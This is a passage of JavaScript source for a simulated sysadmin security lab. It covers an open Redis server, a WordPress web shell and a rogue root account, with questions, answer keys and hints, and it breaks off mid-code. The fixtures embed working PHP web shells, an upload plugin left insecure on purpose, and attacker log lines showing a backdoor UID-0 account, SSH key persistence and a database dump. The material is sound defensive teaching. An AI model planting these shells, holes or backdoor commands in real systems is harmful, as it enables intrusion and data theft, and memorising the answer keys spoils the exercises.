const redisPublic = (m, r) => m.services['redis-server'].active === 'active' && r.bind.some(b => ['0.0.0.0', '*', '::', '-::*', m.ip].includes(b)) && m.ufwAllows('198.51.100.9', 6379);
function ngxLocations(conf) { const out = []; const re = /location\s+(?:(=|~\*|~|\^~)\s+)?("?)([^\s"{]+)\2\s*\{([^{}]*)\}/g; let x; while ((x = re.exec(conf || ''))) out.push({ mod: x[1] || '', pat: x[3], body: x[4] }); return out; }
function ngxMatch(conf, path) {
  const locs = ngxLocations(conf);
  const exact = locs.find(l => l.mod === '=' && l.pat === path); if (exact) return exact;
  const pref = locs.filter(l => (l.mod === '' || l.mod === '^~') && path.startsWith(l.pat)).sort((a, b) => b.pat.length - a.pat.length)[0];
  if (pref?.mod === '^~') return pref;
  for (const l of locs) if (l.mod.startsWith('~')) { try { if (new RegExp(l.pat, l.mod === '~*' ? 'i' : '').test(path)) return l; } catch (e) { /* invalid regex: nginx -t would catch it */ } }
  return pref || null;
}
const denies = l => !!l && /\b(deny\s+all|return\s+40[34])\b/.test(l.body);
const runsPhp = l => !!l && /\bfastcgi_pass\b/.test(l.body);
CASES3.push(
{
  id: 'sec-redis', track: 'sec', no: 'SEC-0985', sev: 'P1', level: 'Intermediate', minutes: 20,
  title: 'Abuse notice: open Redis', host: 'cache-01', from: 'Cloud provider · abuse team',
  summary: 'The provider says Redis on cache-01 answers anyone on the internet, with no password.',
  ticket: ['From the cloud provider: “Our scans show <b>203.0.113.45:6379</b> (Redis) is reachable from the internet with no authentication. Please fix within 24 hours or we will block the port.”', 'Lock Redis down without breaking the shop app, which runs on this same server and uses Redis for sessions and cache. Find out whether anyone already abused it.'],
  setup(m) {
    m.hostname = 'cache-01'; m.write('/etc/hostname', 'cache-01\n');
    m.users.redis = { uid: 112, groups: ['redis'], home: '/var/lib/redis', shell: '/usr/sbin/nologin' };
    m.mkdir('/var/lib/redis', { owner: 'redis', group: 'redis', mode: 0o750 });
    m.write('/etc/redis/redis.conf', '# Redis configuration (trimmed for the lab)\n# By default Redis listens on every interface. Set "bind" to limit that.\nbind 0.0.0.0\nprotected-mode no\nport 6379\nsupervised systemd\ndir /var/lib/redis\ndbfilename dump.rdb\n\n# Require clients to AUTH before any other command.\n# requirepass foobared\n\nmaxmemory 512mb\nmaxmemory-policy allkeys-lru\n', { owner: 'redis', group: 'redis', mode: 0o640 });
    m.write('/srv/app/.env', 'NODE_ENV=production\nPORT=3000\nREDIS_URL=redis://127.0.0.1:6379/0\n', { owner: 'admin', group: 'admin', mode: 0o640 });
    m.write('/var/log/redis/redis-server.log', ['1123:M 28 Nov 2026 09:00:01.112 * Server initialized', '1123:M 28 Nov 2026 09:00:01.113 * Ready to accept connections tcp', '1123:M 30 Nov 2026 02:39:55.020 * 10 changes in 300 seconds. Saving...', '1123:M 30 Nov 2026 02:39:55.031 * DB saved on disk', '1123:M 30 Nov 2026 02:41:07.402 * 1 changes in 900 seconds. Saving...', '1123:M 30 Nov 2026 02:41:07.402 # Failed opening the temp RDB file temp-1123.rdb (in server root dir /etc/cron.d) for saving: Permission denied', '1123:M 30 Nov 2026 02:41:13.019 # Background saving error'].join('\n') + '\n', { owner: 'redis', group: 'adm', mode: 0o640 });
    m.redis = { keys: { ...REDIS_KEYS, backup1: EVIL, backup2: EVIL, backup3: EVIL, backup4: EVIL }, dir: '/etc/cron.d', dbfilename: 'root', live: redisConf(m) };
    m.service('redis-server', { desc: 'Advanced key-value store', user: 'redis', cmd: '/usr/bin/redis-server 0.0.0.0:6379', procName: 'redis-server', listen: mm => mm.redis.live.bind.map(b => ({ proto: 'tcp', addr: b === '*' ? '0.0.0.0' : b.replace(/^-/, ''), port: mm.redis.live.port })),
      onStart: mm => { mm.redis.live = redisConf(mm); mm.redis.dir = '/var/lib/redis'; mm.redis.dbfilename = 'dump.rdb'; mm.services['redis-server'].cmd = `/usr/bin/redis-server ${mm.redis.live.bind.join(' ')}:${mm.redis.live.port}`; } });
    m.flags.appUrl = 'redis://127.0.0.1:6379/0';
    m.service('shop-app', { desc: 'Shop web app', user: 'admin', cmd: 'node /srv/app/server.js', procName: 'node', listen: [{ proto: 'tcp', addr: '127.0.0.1', port: 3000 }], onStart: mm => { mm.flags.appUrl = /REDIS_URL=(\S+)/.exec(mm.read('/srv/app/.env') || '')?.[1] || ''; } });
    const appOk = mm => { const r = mm.redis.live, u = /^redis:\/\/(?:[^:@]*:([^@]*)@)?([^:/]+):(\d+)/.exec(mm.flags.appUrl || ''); if (!u || mm.services['redis-server'].active !== 'active' || mm.services['shop-app'].active !== 'active') return 'redis down'; if (!r.bind.some(b => ['127.0.0.1', '0.0.0.0', '*', '-::*', '::1'].includes(b)) && u[2] === '127.0.0.1') return 'ECONNREFUSED 127.0.0.1:6379'; if (r.pass && decodeURIComponent(u[1] || '') !== r.pass) return u[1] ? 'WRONGPASS invalid username-password pair' : 'NOAUTH Authentication required.'; return null; };
    m.appOk = appOk;
    m.http = req => { if (req.svc !== 'shop-app') return null; const e = appOk(m); return e ? { status: 500, headers: { 'content-type': 'application/json' }, body: `{"status":"error","redis":"${e}"}\n` } : { status: 200, headers: { 'content-type': 'application/json' }, body: '{"status":"ok","redis":"up"}\n' }; };
    m.cmds = {
      'redis-cli': (c, a) => {
        let i = 0, pass = null; const words = [];
        while (i < a.length) { if (a[i] === '-h' || a[i] === '-p' || a[i] === '-n') i += 2; else if (a[i] === '-a') { pass = a[i + 1]; i += 2; } else if (a[i].startsWith('--')) i++; else words.push(a[i++]); }
        const r = c.m.redis, live = r.live, cmd = (words[0] || '').toUpperCase(), args = words.slice(1);
        if (c.m.services['redis-server'].active !== 'active') return R('', 'Could not connect to Redis at 127.0.0.1:6379: Connection refused', 1);
        if (!live.bind.some(b => ['127.0.0.1', '0.0.0.0', '*', '-::*'].includes(b))) return R('', 'Could not connect to Redis at 127.0.0.1:6379: Connection refused', 1);
        if (!cmd) return R('', 'redis-cli: this lab runs one command at a time, e.g. redis-cli KEYS \'*\' or redis-cli -a PASSWORD PING', 2);
        const warn = pass ? 'Warning: Using a password with \'-a\' or \'-u\' option on the command line interface may not be safe.\n' : '';
        if (live.pass && pass !== live.pass) return R(pass ? '(error) WRONGPASS invalid username-password pair or user is disabled.\n' : '(error) NOAUTH Authentication required.\n', warn);
        const keys = Object.keys(r.keys);
        const glob = p => new RegExp('^' + String(p || '*').replace(/[.+^${}()|[\]\\]/g, '\\$&').replace(/\*/g, '.*').replace(/\?/g, '.') + '$');
        switch (cmd) {
          case 'PING': return R('PONG\n', warn);
          case 'DBSIZE': return R(`(integer) ${keys.length}\n`, warn);
          case 'KEYS': return R(keys.filter(k => glob(args[0]).test(k)).map((k, j) => `${j + 1}) "${k}"`).join('\n') + '\n', warn);
          case 'GET': return R(args[0] in r.keys ? JSON.stringify(r.keys[args[0]]) + '\n' : '(nil)\n', warn);
          case 'DEL': { let n = 0; for (const k of args) if (k in r.keys) { delete r.keys[k]; n++; } return R(`(integer) ${n}\n`, warn); }
          case 'FLUSHALL': case 'FLUSHDB': r.keys = {}; return R('OK\n', warn);
          case 'CONFIG': {
            const sub = (args[0] || '').toUpperCase(), k = (args[1] || '').toLowerCase();
            const vals = { dir: r.dir, dbfilename: r.dbfilename, bind: live.bind.join(' '), 'protected-mode': live.prot ? 'yes' : 'no', requirepass: live.pass || '', port: String(live.port) };
            if (sub === 'GET') return R(Object.keys(vals).filter(x => glob(k).test(x)).map((x, j) => `${2 * j + 1}) "${x}"\n${2 * j + 2}) "${vals[x]}"`).join('\n') + '\n', warn);
            if (sub === 'SET' && k === 'dir') { r.dir = args[2]; return R('OK\n', warn); }
            if (sub === 'SET' && k === 'dbfilename') { r.dbfilename = args[2]; return R('OK\n', warn); }
            return R('', '(lab) supported: CONFIG GET name, CONFIG SET dir|dbfilename value. Change bind and requirepass in /etc/redis/redis.conf and restart.', 1);
          }
          case 'INFO': return R(`# Server\nredis_version:7.0.15\nos:Linux 6.1.0-27-amd64 x86_64\ntcp_port:${live.port}\nconfig_file:/etc/redis/redis.conf\n# Clients\nconnected_clients:3\n# Persistence\nrdb_last_bgsave_status:${r.dir === '/var/lib/redis' ? 'ok' : 'err'}\n# Keyspace\ndb0:keys=${keys.length},expires=2\n`, warn);
          case 'CLIENT': return R(`id=7 addr=127.0.0.1:52144 laddr=127.0.0.1:6379 fd=8 name= age=88211 idle=0 cmd=client|list user=default\nid=9 addr=127.0.0.1:52160 laddr=127.0.0.1:6379 fd=9 name=shop-app age=88209 idle=1 cmd=get user=default\n`, warn);
          case 'SAVE': case 'BGSAVE': return r.dir === '/var/lib/redis' ? R(cmd === 'SAVE' ? 'OK\n' : 'Background saving started\n', warn) : R('', `(error) ERR Failed opening the temp RDB file temp-1123.rdb (in server root dir ${r.dir}) for saving: Permission denied`, 1);
          default: return R('', `(error) ERR unknown command '${words[0]}' (this lab supports PING, KEYS, GET, DEL, FLUSHALL, DBSIZE, CONFIG GET/SET, INFO, CLIENT LIST, SAVE)`, 1);
        }
      },
      'outside-scan': (c) => {
        const rows = [['22/tcp', c.m.ufwAllows('198.51.100.9', 22) ? 'open' : 'filtered', 'ssh']];
        const r = c.m.redis.live, pub = redisPublic(c.m, r);
        rows.push(['6379/tcp', pub ? 'open' : (c.m.ufwAllows('198.51.100.9', 6379) ? 'closed' : 'filtered'), pub ? (r.pass ? 'redis (password required)' : 'redis (NO AUTHENTICATION)') : 'redis']);
        return R(`Scanning 203.0.113.45 from the internet, as the provider's abuse scanner does…\nPORT      STATE     SERVICE\n${rows.map(x => `${x[0].padEnd(9)} ${x[1].padEnd(9)} ${x[2]}`).join('\n')}\n`);
      },
    };
    m.cmds['redis-cli'].help = 'talk to Redis: redis-cli KEYS \'*\', redis-cli CONFIG GET dir, redis-cli -a PASSWORD PING';
    m.cmds['outside-scan'].help = 'check what the internet can reach on this server';
  },
  questions: [
    { text: 'Which directory had the attacker told Redis to save into?', answers: ['/etc/cron.d', '/etc/cron.d/'] },
    { text: 'Which address would their cron job have downloaded a script from?', answers: ['198.51.100.200', 'http://198.51.100.200/x.sh'] },
  ],
  objectives: [
    { text: 'Port 6379 is no longer reachable from the internet', check: m => !redisPublic(m, m.redis.live) },
    { text: 'Redis requires a strong password (12+ characters, not the example)', check: m => { const p = m.redis.live.pass; return !!p && p.length >= 12 && p !== 'foobared'; } },
    { text: 'The shop app still talks to Redis', check: m => !m.appOk(m) },
    { text: 'The attacker’s keys are gone and Redis saves to /var/lib/redis again', check: m => !Object.keys(m.redis.keys).some(k => /^backup\d/.test(k)) && m.redis.dir === '/var/lib/redis' },
  ],
  hints: [
    'Confirm the report: <code>outside-scan</code> and <code>sudo ss -tlnp</code>. Then see what is stored: <code>redis-cli KEYS \'*\'</code>, <code>redis-cli GET backup1</code>, <code>redis-cli CONFIG GET dir</code>.',
    'Read <code>sudo tail /var/log/redis/redis-server.log</code>. Redis runs as the <code>redis</code> user, which is the only reason that write failed.',
    'In <code>sudo nano /etc/redis/redis.conf</code>: <code>bind 127.0.0.1 ::1</code>, <code>protected-mode yes</code> and <code>requirepass</code> with a long random password. Then <code>sudo systemctl restart redis-server</code> (this also resets the runtime dir).',
    'The app needs the password too: <code>REDIS_URL=redis://:PASSWORD@127.0.0.1:6379/0</code> in <code>/srv/app/.env</code>, then <code>sudo systemctl restart shop-app</code> and <code>curl localhost:3000/health</code>. Remove their keys: <code>redis-cli -a PASSWORD DEL backup1 backup2 backup3 backup4</code>.',
  ],
  learned: [
    '<b>Databases don’t belong on the internet.</b> Bind to localhost or a private address, and firewall the port as a second layer.',
    '<b>An open Redis is remote code execution.</b> The known attack sets <code>dir</code> to a cron folder and saves a “database” that is really a cron job. Here it failed only because Redis runs as an unprivileged user.',
    '<b>Every client needs the new password.</b> Locking the server without updating the app’s connection string just turns a security incident into an outage.',
    '<b>Answer the abuse team.</b> Tell them what was exposed, what you changed, and that you checked for misuse. They can re-scan to confirm.',
  ],
},
{
  id: 'sec-webshell', track: 'sec', no: 'SEC-0989', sev: 'P1', level: 'Intermediate', minutes: 25,
  title: 'A PHP file in the uploads folder', host: 'blog-01', from: 'Malware scanner · nightly scan',
  summary: 'The scanner found a PHP file where only images should be. Someone is running commands.',
  ticket: ['The nightly malware scan flagged <code>/var/www/blog/wp-content/uploads/2026/11/thumb.php</code> on the company blog. The uploads folder should only ever contain images.', 'Remove what the attacker left, close the way they got in, and make sure nginx can never run PHP from uploads again, without taking the blog offline.'],
  setup(m) {
    m.hostname = 'blog-01'; m.write('/etc/hostname', 'blog-01\n');
    const conf = `server {
    listen 80;
    server_name blog.example.com;
    root /var/www/blog;
    index index.php;

    location / {
        try_files $uri $uri/ /index.php?$args;
    }

    location ~ \\.php$ {
        fastcgi_pass unix:/run/php/php8.2-fpm.sock;
        fastcgi_param SCRIPT_FILENAME $document_root$fastcgi_script_name;
    }
}
`;
    addNginx(m, { name: 'blog.conf', conf });
    m.service('php8.2-fpm', { desc: 'The PHP 8.2 FastCGI Process Manager', cmd: 'php-fpm: master process (/etc/php/8.2/fpm/php-fpm.conf)', procName: 'php-fpm8.2', listen: [] });
    const W = { owner: 'www-data', group: 'www-data' };
    m.write('/var/www/blog/index.php', '<?php\n/** Front to the WordPress application. */\ndefine( \'WP_USE_THEMES\', true );\nrequire __DIR__ . \'/wp-blog-header.php\';\n', W);
    m.write('/var/www/blog/wp-config.php', "<?php\ndefine( 'DB_NAME', 'blog' );\ndefine( 'DB_USER', 'blog' );\ndefine( 'DB_PASSWORD', 'Wp-7Kq2-blog-2024' );\ndefine( 'DB_HOST', 'localhost' );\n", { ...W, mode: 0o640 });
    m.write('/var/www/blog/wp-content/plugins/classic-editor/classic-editor.php', '<?php /* Plugin Name: Classic Editor  Version: 1.6.5 */\n', W);
    m.write('/var/www/blog/wp-content/plugins/simple-file-upload/simple-file-upload.php', "<?php\n/* Plugin Name: Simple File Upload  Version: 1.2.0 */\nadd_action( 'wp_ajax_nopriv_sfu_upload', 'sfu_upload' );   // no login needed\nfunction sfu_upload() {\n    move_uploaded_file( $_FILES['file']['tmp_name'], wp_upload_dir()['path'] . '/' . $_FILES['file']['name'] );   // no type check\n}\n", W);
    m.write('/var/www/blog/wp-content/plugins/simple-file-upload/readme.txt', '=== Simple File Upload ===\nStable tag: 1.2.0\n\n== Changelog ==\n= 1.2.1 =\n* Security: only allow image uploads; require login (arbitrary file upload in 1.2.0).\n', W);
    for (const f of ['2026/10/autumn-meetup.jpg', '2026/11/team-photo.jpg', '2026/11/banner.png', '2026/11/q4-roadmap.png']) m.write('/var/www/blog/wp-content/uploads/' + f, '', { ...W, size: 180000 + f.length * 900 });
    m.write('/var/www/blog/wp-content/uploads/2026/11/thumb.php', "<?php if (isset($_REQUEST['c'])) { echo '<pre>'; system($_REQUEST['c']); } ?>\n", W);
    m.write('/var/www/blog/wp-content/uploads/2026/10/.wp-cache.php', "<?php @eval(base64_decode($_POST['k'])); ?>\n", W);
    m.flags.plugin = { active: true, version: '1.2.0' };
    const A = '192.0.2.147', ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36';
    const L = (ip, t, req, st, size, agent) => `${ip} - - [30/Nov/2026:${t} +0000] "${req}" ${st} ${size} "-" "${agent}"`;
    const log = [L('203.0.113.21', '01:40:12', 'GET / HTTP/1.1', 200, 18211, ua), L('203.0.113.58', '01:44:03', 'GET /2026/11/q4-roadmap/ HTTP/1.1', 200, 22140, ua), L('203.0.113.58', '01:44:04', 'GET /wp-content/uploads/2026/11/q4-roadmap.png HTTP/1.1', 200, 190812, ua),
      L(A, '01:57:41', 'GET /wp-content/plugins/simple-file-upload/readme.txt HTTP/1.1', 200, 214, 'python-requests/2.31.0'), L(A, '01:58:02', 'POST /wp-admin/admin-ajax.php?action=sfu_upload HTTP/1.1', 200, 2, 'python-requests/2.31.0'),
      L(A, '01:58:03', 'GET /wp-content/uploads/2026/11/thumb.php HTTP/1.1', 200, 0, 'python-requests/2.31.0'), L(A, '02:01:17', 'GET /wp-content/uploads/2026/11/thumb.php?c=id HTTP/1.1', 200, 54, ua),
      L('203.0.113.77', '02:01:40', 'GET / HTTP/1.1', 200, 18211, ua), L(A, '02:01:52', 'GET /wp-content/uploads/2026/11/thumb.php?c=cat+../../../../wp-config.php HTTP/1.1', 200, 1712, ua),
      L(A, '02:03:30', 'GET /wp-content/uploads/2026/11/thumb.php?c=echo+PD9waHAgQGV2YWw...+|+base64+-d+>+../10/.wp-cache.php HTTP/1.1', 200, 11, ua), L(A, '02:03:58', 'POST /wp-content/uploads/2026/10/.wp-cache.php HTTP/1.1', 200, 88, ua),
      L('203.0.113.21', '02:10:19', 'GET /feed/ HTTP/1.1', 200, 9921, 'Feedly/1.0'), L(A, '02:14:05', 'GET /wp-content/uploads/2026/11/thumb.php?c=uname+-a HTTP/1.1', 200, 104, ua)];
    m.write('/var/log/nginx/access.log', log.join('\n') + '\n', { owner: 'www-data', group: 'adm', mode: 0o640 });
    const page = '<!doctype html><title>Field Notes</title><h1>Field Notes: the company blog</h1>\n';
    m.http = req => {
      const live = m.flags.nginxLive, path = req.path.split('?')[0], q = new URLSearchParams(req.path.split('?')[1] || '');
      const php = p => { const l = ngxMatch(live, p); if (denies(l)) return { status: 403, body: '<html><head><title>403 Forbidden</title></head><body><center><h1>403 Forbidden</h1></center></body></html>\n' }; if (!runsPhp(l)) return null; if (m.services['php8.2-fpm'].active !== 'active') return { status: 502, body: '<h1>502 Bad Gateway</h1>\n' }; if (!m.node('/var/www/blog' + p)) return { status: 404, body: 'File not found.\n' }; if (p.includes('/uploads/')) return { status: 200, body: q.get('c') === 'id' ? '<pre>uid=33(www-data) gid=33(www-data) groups=33(www-data)\n' : q.get('c') ? '<pre>(command output)\n' : '' }; return { status: 200, body: page }; };
      if (/\.php$/.test(path)) { const r = php(path); if (r) return r; const n = m.node('/var/www/blog' + path); return n ? { status: 200, headers: { 'content-type': 'application/octet-stream' }, body: n.content } : { status: 404, body: '404 Not Found\n' }; }
      const l = ngxMatch(live, path); if (denies(l)) return { status: 403, body: '403 Forbidden\n' };
      const n = m.node('/var/www/blog' + path); if (n && n.type === 'f') return { status: 200, headers: { 'content-type': 'image/png' }, body: '' };
      return php('/index.php') || { status: 200, headers: { 'content-type': 'application/octet-stream' }, body: m.read('/var/www/blog/index.php') };
    };
    m.cmds = {
      wp: (c, a) => {
        if (c.user === 'root' && !a.includes('--allow-root')) return R('', "Error: YIKES! It looks like you're running this as root. You probably meant to run this as the user that your WordPress installation exists under.\n(Run it as www-data: sudo -u www-data wp …)", 1);
        if (c.user !== 'www-data' && c.user !== 'root') return R('', 'Error: Unable to read wp-config.php: Permission denied (run it as www-data: sudo -u www-data wp …)', 1);
        const w = a.filter(x => !x.startsWith('--')), p = c.m.flags.plugin, exists = !!c.m.node('/var/www/blog/wp-content/plugins/simple-file-upload');
        if (w[0] !== 'plugin') return R('', 'wp: this lab supports "wp plugin list", "wp plugin deactivate NAME" and "wp plugin update NAME"', 1);
        if (w[1] === 'list') return R(`+---------------------+----------+-----------+---------+\n| name                | status   | update    | version |\n+---------------------+----------+-----------+---------+\n| classic-editor      | active   | none      | 1.6.5   |\n${exists ? `| simple-file-upload  | ${(p.active ? 'active' : 'inactive').padEnd(8)} | ${p.version === '1.2.0' ? 'available' : 'none     '} | ${p.version}   |\n` : ''}+---------------------+----------+-----------+---------+\n`);
        if (w[2] !== 'simple-file-upload') return R('', `Warning: The '${w[2] || ''}' plugin could not be found.`, 1);
        if (!exists) return R('', "Warning: The 'simple-file-upload' plugin could not be found.", 1);
        if (w[1] === 'deactivate') { p.active = false; return R("Plugin 'simple-file-upload' deactivated.\nSuccess: Deactivated 1 of 1 plugins.\n"); }
        if (w[1] === 'update') { p.version = '1.2.1'; return R('Downloading update from https://downloads.wordpress.org/plugin/simple-file-upload.1.2.1.zip...\nUnpacking the update...\nInstalling the latest version...\nPlugin updated successfully.\nSuccess: Updated 1 of 1 plugins.\n'); }
        return R('', 'wp: supported: plugin list | deactivate | update', 1);
      },
    };
    m.cmds.wp.help = 'WordPress CLI: sudo -u www-data wp plugin list';
  },
  questions: [
    { text: 'Which IP address used the web shell?', answers: ['192.0.2.147'] },
    { text: 'How many PHP files did the attacker leave in the uploads folder?', answers: ['2', 'two'] },
  ],
  objectives: [
    { text: 'Every PHP file in the uploads folder is deleted', check: m => ![...m.fs.keys()].some(k => k.startsWith('/var/www/blog/wp-content/uploads/') && /\.php$/i.test(k)) },
    { text: 'nginx refuses to run PHP from uploads (and is serving that config)', check: m => denies(ngxMatch(m.flags.nginxLive, '/wp-content/uploads/2026/12/x.php')) && m.services.nginx.active === 'active' },
    { text: 'The vulnerable upload plugin is switched off or patched', check: m => !m.node('/var/www/blog/wp-content/plugins/simple-file-upload') || !m.flags.plugin.active || m.flags.plugin.version !== '1.2.0' },
    { text: 'The blog itself still works', check: m => runsPhp(ngxMatch(m.flags.nginxLive, '/index.php')) && m.services.nginx.active === 'active' && m.services['php8.2-fpm'].active === 'active' },
  ],
  hints: [
    'Who used it? <code>sudo grep thumb.php /var/log/nginx/access.log</code>. Then follow that IP: <code>sudo grep 192.0.2.147 /var/log/nginx/access.log</code>. What did they request just before the shell appeared?',
    'Attackers leave spares. <code>find /var/www/blog/wp-content/uploads -name "*.php"</code> also shows hidden files. Delete them all with <code>sudo rm</code>.',
    'The upload came through <code>admin-ajax.php?action=sfu_upload</code>: <code>sudo -u www-data wp plugin list</code>, then <code>deactivate</code> or <code>update</code> simple-file-upload.',
    'nginx uses the <b>first</b> regex location that matches, so put this <i>above</i> the <code>\\.php$</code> block: <code>location ~* ^/wp-content/uploads/.*\\.php$ { deny all; }</code>. Then <code>sudo nginx -t</code>, <code>sudo systemctl reload nginx</code>, and test with <code>curl -I http://localhost/wp-content/uploads/2026/11/thumb.php</code>.',
  ],
  learned: [
    '<b>A web shell is a remote terminal.</b> Anything www-data can do, the attacker could do: here they read <code>wp-config.php</code>, so the database password must be changed too.',
    '<b>Look for the second shell.</b> The first thing attackers do is plant a backup. Hidden names like <code>.wp-cache.php</code> are common.',
    '<b>Never execute uploads.</b> Upload folders should serve files, not run them. The nginx rule protects you even when the next plugin is vulnerable.',
    '<b>Regex locations are first-match.</b> A deny rule placed after the general <code>\\.php$</code> block never runs. Always test the exact URL after reloading.',
  ],
},
{
  id: 'sec-rogue', track: 'sec', no: 'SEC-0993', sev: 'P1', level: 'Advanced', minutes: 25,
  title: 'A second root account', host: 'db-02', from: 'Weekly account audit',
  summary: 'An account nobody created has UID 0, the same power as root.',
  ticket: ['The weekly audit script reports: <code>db-02: 2 accounts with UID 0 (root, sysupdate)</code>. Nobody on the team created <b>sysupdate</b>.', 'Work out how they got in, remove every way back in, and leave the server running. It is the production database.'],
  setup(m) {
    m.hostname = 'db-02'; m.write('/etc/hostname', 'db-02\n');
    m.users.postgres = { uid: 112, groups: ['postgres'], home: '/var/lib/postgresql', shell: '/bin/bash' };
    m.users.jdev = { uid: 1009, groups: ['jdev', 'sudo'], home: '/home/jdev', shell: '/bin/bash' };
    m.users.sysupdate = { uid: 0, groups: ['root'], home: '/var/tmp/.sysupdate', shell: '/bin/bash' };
    m.mkdir('/home/jdev', { owner: 'jdev', group: 'jdev', mode: 0o750 });
    m.mkdir('/var/tmp/.sysupdate', { mode: 0o700 });
    m.write('/var/tmp/.sysupdate/.bash_history', 'id\ncat /etc/shadow\npg_dumpall | gzip > /var/tmp/.sysupdate/db.gz\n', { mode: 0o600 });
    m.write('/var/tmp/.sysupdate/db.gz', '', { mode: 0o600, size: 412 * M });
    const writeGroup = () => m.write('/etc/group', `root:x:0:\nadm:x:4:admin\nsudo:x:27:${Object.entries(m.users).filter(([u, v]) => v.groups.includes('sudo') && u !== 'root').map(([u]) => u).join(',')}\npostgres:x:112:\nadmin:x:1000:\njdev:x:1009:\n`);
    m.writePasswd = () => m.write('/etc/passwd', m.passwd());
    m.writePasswd(); writeGroup();
    m.write('/etc/shadow', 'root:*:19700:0:99999:7:::\nadmin:$y$j9T$Qm1...:19700:0:99999:7:::\njdev:$y$j9T$aa9...:20039:0:99999:7:::\nsysupdate:$y$j9T$Zx0...:20422:0:99999:7:::\n', { mode: 0o640, group: 'shadow' });
    m.write('/etc/ssh/sshd_config', 'Port 22\nPermitRootLogin prohibit-password\nPasswordAuthentication yes\nPubkeyAuthentication yes\nUsePAM yes\n');
    m.mkdir('/root/.ssh', { mode: 0o700 });
    m.write('/root/.ssh/authorized_keys', 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHq0Lm3Kd8sV2xY7cB4nZ1eR6tP9wQ5uJ0aF3gH2iK8L admin@ops-laptop\nssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQC7xP2mQ9vL4kR8sT1wY6zN3bJ5hF0dG7cA2eK9uI4oM1pW8 backup@db-02\n', { mode: 0o600 });
    const ATK = '198.51.100.61';
    const auth = ['Nov 12 09:02:11 db-02 usermod[2210]: add \'jdev\' to group \'sudo\'', 'Nov 12 09:02:11 db-02 usermod[2210]: add \'jdev\' to shadow group \'sudo\''];
    for (let i = 0; i < 6; i++) auth.push(`Nov 30 01:0${i + 2}:${two(11 + i * 7)} db-02 sshd[44${10 + i}]: Failed password for jdev from ${ATK} port ${50100 + i} ssh2`);
    auth.push(`Nov 30 01:12:44 db-02 sshd[4430]: Accepted password for jdev from ${ATK} port 50122 ssh2`,
      `Nov 30 01:13:02 db-02 sudo:     jdev : TTY=pts/1 ; PWD=/home/jdev ; USER=root ; COMMAND=/usr/sbin/useradd -o -u 0 -g 0 -M -d /var/tmp/.sysupdate -s /bin/bash sysupdate`,
      'Nov 30 01:13:09 db-02 useradd[4466]: new user: name=sysupdate, UID=0, GID=0, home=/var/tmp/.sysupdate, shell=/bin/bash, from=/dev/pts/1',
      'Nov 30 01:13:14 db-02 sudo:     jdev : TTY=pts/1 ; PWD=/home/jdev ; USER=root ; COMMAND=/usr/bin/passwd sysupdate',
      'Nov 30 01:13:20 db-02 sudo:     jdev : TTY=pts/1 ; PWD=/home/jdev ; USER=root ; COMMAND=/usr/bin/tee -a /root/.ssh/authorized_keys',
      'Nov 30 01:14:02 db-02 sshd[4430]: pam_unix(sshd:session): session closed for user jdev',
      `Nov 30 01:15:30 db-02 sshd[4520]: Accepted password for sysupdate from ${ATK} port 50188 ssh2`,
      `Nov 30 01:16:47 db-02 sshd[4551]: Accepted publickey for root from ${ATK} port 50201 ssh2: RSA SHA256:7mJ2kR9vX4cP1sL8nB3qW6tY0zH5fD2aG9eK4uI1oM0`);
    m.node('/var/log/auth.log').content = auth.join('\n') + '\n';
    m.write('/home/admin/onboarding.txt', 'Nov 12: jdev (intern) needs to restart postgres while I am away. Added to sudo for now -- remove after the 20th! -- admin\n', { owner: 'admin', group: 'admin' });
    m.service('postgresql', { desc: 'PostgreSQL RDBMS', user: 'postgres', cmd: '/usr/lib/postgresql/15/bin/postgres -D /var/lib/postgresql/15/main', procName: 'postgres', listen: [{ proto: 'tcp', addr: '127.0.0.1', port: 5432 }] });
    m.spawn({ pid: 4533, user: 'sysupdate', cmd: '-bash', tty: 'pts/2', stat: 'Ss+' });
    m.spawn({ pid: 4560, user: 'sysupdate', cmd: 'pg_dumpall', tty: 'pts/2', stat: 'S+', cpu: 3.1 });
    m.sessions.push({ user: 'sysupdate', tty: 'pts/2', from: ATK, at: '01:15' });
    m.lastLog.unshift(`sysupdate pts/2        ${ATK}    Mon Nov 30 01:15   still logged in`, `root     pts/3        ${ATK}    Mon Nov 30 01:16 - 01:19  (00:03)`, `jdev     pts/1        ${ATK}    Mon Nov 30 01:12 - 01:14  (00:01)`);
    m.onTick = mm => { mm.sessions = mm.sessions.filter(s => s.user !== 'sysupdate' || mm.procs.some(p => p.user === 'sysupdate')); };
    const gone = (name, msg) => R('', msg || `userdel: user '${name}' does not exist`, 6);
    m.cmds = {
      userdel: (c, a) => {
        const deny = needRoot(c, 'userdel: cannot lock /etc/passwd; try again later.'); if (deny) return R('', 'userdel: Permission denied.\nuserdel: cannot lock /etc/passwd; try again later. (try sudo)', 1);
        const name = a.filter(x => !x.startsWith('-')).pop(), force = a.some(x => /^-[a-z]*f/.test(x) || x === '--force'); const u = c.m.users[name];
        if (!u) return gone(name); if (name === 'root') return R('', 'userdel: (lab) refusing to delete root', 1);
        const proc = c.m.procs.find(p => p.user === name) || (u.uid === 0 ? { pid: 1 } : null);
        if (proc && !force) return R('', `userdel: user ${name} is currently used by process ${proc.pid}`, 8);
        delete c.m.users[name]; c.m.writePasswd(); writeGroup();
        c.m.node('/etc/shadow').content = c.m.node('/etc/shadow').content.split('\n').filter(l => !l.startsWith(name + ':')).join('\n');
        if (a.some(x => /^-[a-z]*r/.test(x))) c.m.remove(u.home);
        return R('', u.uid === 0 && force ? `userdel: user ${name} is currently used by process 1\n(-f: removed anyway. Expected here: it shares UID 0 with root, so every root process "belongs" to it.)` : '');
      },
      gpasswd: (c, a) => {
        const di = a.indexOf('-d'); if (di < 0) return R('', 'Usage: gpasswd -d USER GROUP', 2);
        if (c.user !== 'root') return R('', 'gpasswd: Permission denied. (try sudo)', 1);
        const user = a[di + 1], grp = a.filter((x, j) => j !== di && j !== di + 1 && !x.startsWith('-'))[0];
        const u = c.m.users[user]; if (!u) return R('', `gpasswd: user '${user}' does not exist`, 3);
        if (!u.groups.includes(grp)) return R('', `gpasswd: user '${user}' is not a member of '${grp}'`, 3);
        u.groups = u.groups.filter(g => g !== grp); writeGroup(); return R(`Removing user ${user} from group ${grp}\n`);
      },
      deluser: (c, a) => {
        const w = a.filter(x => !x.startsWith('-'));
